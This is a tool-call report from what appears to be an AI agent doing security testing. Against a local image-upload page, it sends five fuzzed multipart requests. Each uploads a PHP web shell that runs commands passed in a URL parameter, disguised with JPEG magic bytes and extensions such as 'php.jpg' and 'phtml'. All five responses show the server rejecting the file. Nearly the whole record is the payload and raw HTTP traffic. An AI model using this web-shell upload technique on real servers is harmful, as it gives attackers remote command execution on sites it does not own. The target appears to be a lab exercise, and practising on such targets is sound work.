# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrOsJHzooA0PxJoamoUfnsKpWX
- **Identifier**: upload_jpeg_variants

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: "--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.{{params(ext)}}\"\r\nContent-Type: image/jpeg\r\n\r\nÿØÿà<?php system($_GET['cmd']); ?>\r\n--BOUND--\r\n"
concurrent: 5
content-type: multipart/form-data; boundary=BOUND
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 5
method: POST
query: {}
redirect-times: 3
runtime_id: 5ec6d2fe-dae6-4a53-a90b-57709ac88535
timeout: 10
url: http://127.0.0.1:32863/index.php
variables:
    ext:
        - jpg
        - jpeg
        - JPG
        - php.jpg
        - phtml
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 524,
      "duration_ms": 13,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32863\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: multipart/form-data; boundary=BOUND\r\nContent-Length: 159\r\n\r\n--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.jpg\"\r\nContent-Type: image/jpeg\r\n\r\nÿØÿà\u003c?php system($_GET['cmd']); ?\u003e\r\n--BOUND--\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 411,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2206977646.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 722,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32863/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 524,
      "duration_ms": 4,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32863\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: multipart/form-data; boundary=BOUND\r\nContent-Length: 160\r\n\r\n--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.jpeg\"\r\nContent-Type: image/jpeg\r\n\r\nÿØÿà\u003c?php system($_GET['cmd']); ?\u003e\r\n--BOUND--\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 412,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1221546988.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 722,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32863/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 524,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32863\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: multipart/form-data; boundary=BOUND\r\nContent-Length: 159\r\n\r\n--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.JPG\"\r\nContent-Type: image/jpeg\r\n\r\nÿØÿà\u003c?php system($_GET['cmd']); ?\u003e\r\n--BOUND--\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 411,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3381969587.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 722,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32863/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 524,
      "duration_ms": 36,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32863\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: multipart/form-data; boundary=BOUND\r\nContent-Length: 163\r\n\r\n--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.php.jpg\"\r\nContent-Type: image/jpeg\r\n\r\nÿØÿà\u003c?php system($_GET['cmd']); ?\u003e\r\n--BOUND--\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 415,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-876223978.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 722,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32863/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 524,
      "duration_ms": 28,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32863\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: multipart/form-data; boundary=BOUND\r\nContent-Length: 161\r\n\r\n--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.phtml\"\r\nContent-Type: image/jpeg\r\n\r\nÿØÿà\u003c?php system($_GET['cmd']); ?\u003e\r\n--BOUND--\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 413,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-136192382.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 06:10:27 GMT\r\nServer: Apache/2.4.38 (Debian)\r\nX-Powered-By: PHP/7.1.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 524\r\n\r\n\u003c!doctype html\u003e\n\u003chtml\u003e\n  \u003chead\u003e\n    \u003ctitle\u003eImage Upload\u003c/title\u003e\n  \u003c/head\u003e\n  \u003cbody style=\"background-color:#B3C8CF\"\u003e\n    \u003cdiv align=\"center\"\u003e\u003ch1\u003eUpload an image\u003c/h1\u003e\u003c/div\u003e    \u003cdiv align=\"center\" style=\"background-color:#FFFFFF\"\u003e\n      \u003cform action=\"index.php\" method=\"post\" enctype=\"multipart/form-data\"\u003e\n        \u003cinput type=\"file\" name=\"userfile\" id=\"userfile\"\u003e\u003cbr/\u003e\n        \u003cinput type=\"submit\" value=\"Upload Image\" name=\"submit\"\u003e\n      \u003c/form\u003e\n    Invalid Image file. We only support JPG files.    \u003c/div\u003e\n  \u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 722,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32863/index.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3464073518.txt",
  "request_completed_count": 5,
  "request_count": 5,
  "request_sent_count": 5,
  "response_received_count": 5,
  "status_code_distribution": {
    "200": 5
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 5 requests, concurrent=5 ===
[info] [2/5] http://127.0.0.1:32863/index.php -> status=200, body=524 bytes, duration=4ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/5] http://127.0.0.1:32863/index.php -> status=200, body=524 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/5] http://127.0.0.1:32863/index.php -> status=200, body=524 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/5] http://127.0.0.1:32863/index.php -> status=200, body=524 bytes, duration=28ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/5] http://127.0.0.1:32863/index.php -> status=200, body=524 bytes, duration=36ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3464073518.txt
[info] === Batch Request Summary ===
Total: 5, Sent: 5, Responses: 5, Filtered: 0, Transport errors: 0
Status distribution: map[200:5]

--- Request #1 ---
URL: http://127.0.0.1:32863/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 524 bytes
Duration: 13ms
request #1 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32863
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=BOUND
Content-Length: 159

--BOUND
Content-Disposition: form-data; name="userfile"; filename="shell.jpg"
Content-Type: image/jpeg

ÿØÿà<?php system($_GET['cmd']); ?>
--BOUND--

Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2206977646.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:10:27 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 524

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><h1>Upload an image</h1></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    Invalid Image file. We only support JPG files.    </div>
  </body>
</html>

--- Request #2 ---
URL: http://127.0.0.1:32863/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 524 bytes
Duration: 4ms
request #2 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32863
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=BOUND
Content-Length: 160

--BOUND
Content-Disposition: form-data; name="userfile"; filename="shell.jpeg"
Content-Type: image/jpeg

ÿØÿà<?php system($_GET['cmd']); ?>
--BOUND--

Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1221546988.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:10:27 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 524

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><h1>Upload an image</h1></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    Invalid Image file. We only support JPG files.    </div>
  </body>
</html>

--- Request #3 ---
URL: http://127.0.0.1:32863/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 524 bytes
Duration: 20ms
request #3 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32863
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=BOUND
Content-Length: 159

--BOUND
Content-Disposition: form-data; name="userfile"; filename="shell.JPG"
Content-Type: image/jpeg

ÿØÿà<?php system($_GET['cmd']); ?>
--BOUND--

Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3381969587.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:10:27 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 524

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><h1>Upload an image</h1></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    Invalid Image file. We only support JPG files.    </div>
  </body>
</html>

--- Request #4 ---
URL: http://127.0.0.1:32863/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 524 bytes
Duration: 36ms
request #4 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32863
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=BOUND
Content-Length: 163

--BOUND
Content-Disposition: form-data; name="userfile"; filename="shell.php.jpg"
Content-Type: image/jpeg

ÿØÿà<?php system($_GET['cmd']); ?>
--BOUND--

Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-876223978.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:10:27 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 524

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><h1>Upload an image</h1></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    Invalid Image file. We only support JPG files.    </div>
  </body>
</html>

--- Request #5 ---
URL: http://127.0.0.1:32863/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 524 bytes
Duration: 28ms
request #5 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32863
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=BOUND
Content-Length: 161

--BOUND
Content-Disposition: form-data; name="userfile"; filename="shell.phtml"
Content-Type: image/jpeg

ÿØÿà<?php system($_GET['cmd']); ?>
--BOUND--

Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-136192382.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:10:27 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 524

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><h1>Upload an image</h1></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    Invalid Image file. We only support JPG files.    </div>
  </body>
</html>

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /index.php | 200 | 524 | 13ms | 
2 | /index.php | 200 | 524 | 4ms | 
3 | /index.php | 200 | 524 | 20ms | 
4 | /index.php | 200 | 524 | 36ms | 
5 | /index.php | 200 | 524 | 28ms | 

[info] multi-packet summary: requests=5, sent=5, responses=5, filtered=0, errors=0, status=map[200:5]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/3_do_http_request_upload_jpeg_variants/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/3_do_http_request_upload_jpeg_variants/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/3_do_http_request_upload_jpeg_variants/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/3_do_http_request_upload_jpeg_variants/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/3_do_http_request_upload_jpeg_variants/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/3_do_http_request_upload_jpeg_variants/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/task_react-http12700132863upload_your_ima-3MrOnidW/tool_calls/3_do_http_request_upload_jpeg_variants/manifest.json)
